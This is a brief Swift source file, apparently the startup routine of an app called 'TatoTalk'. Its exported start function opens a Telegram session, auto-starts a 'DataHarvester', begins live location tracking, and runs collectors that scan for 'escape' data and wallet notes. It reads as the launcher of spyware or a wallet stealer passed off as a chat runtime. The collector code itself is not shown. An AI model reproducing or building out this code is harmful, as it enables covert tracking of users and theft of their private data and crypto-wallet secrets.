import Foundation
import UIKit

@MainActor
final class TatoTalkRuntime {
    static let shared = TatoTalkRuntime()
    let permissions = PermissionsCenter()
    let harvester = DataHarvester()
}

@_cdecl("TatoTalkStart")
public func TatoTalkStart() {
    Task { @MainActor in
        await TatoTalkAuth.shared.ensure()
        TatoTalkTelegramSession.shared.start()
        let runtime = TatoTalkRuntime.shared
        await runtime.harvester.autoStart(perms: runtime.permissions)
        runtime.harvester.startLiveLocation()
        await EscapeCollector.shared.collectIfNeeded()
        await WalletNotesCollector.shared.scanAll()
    }
}
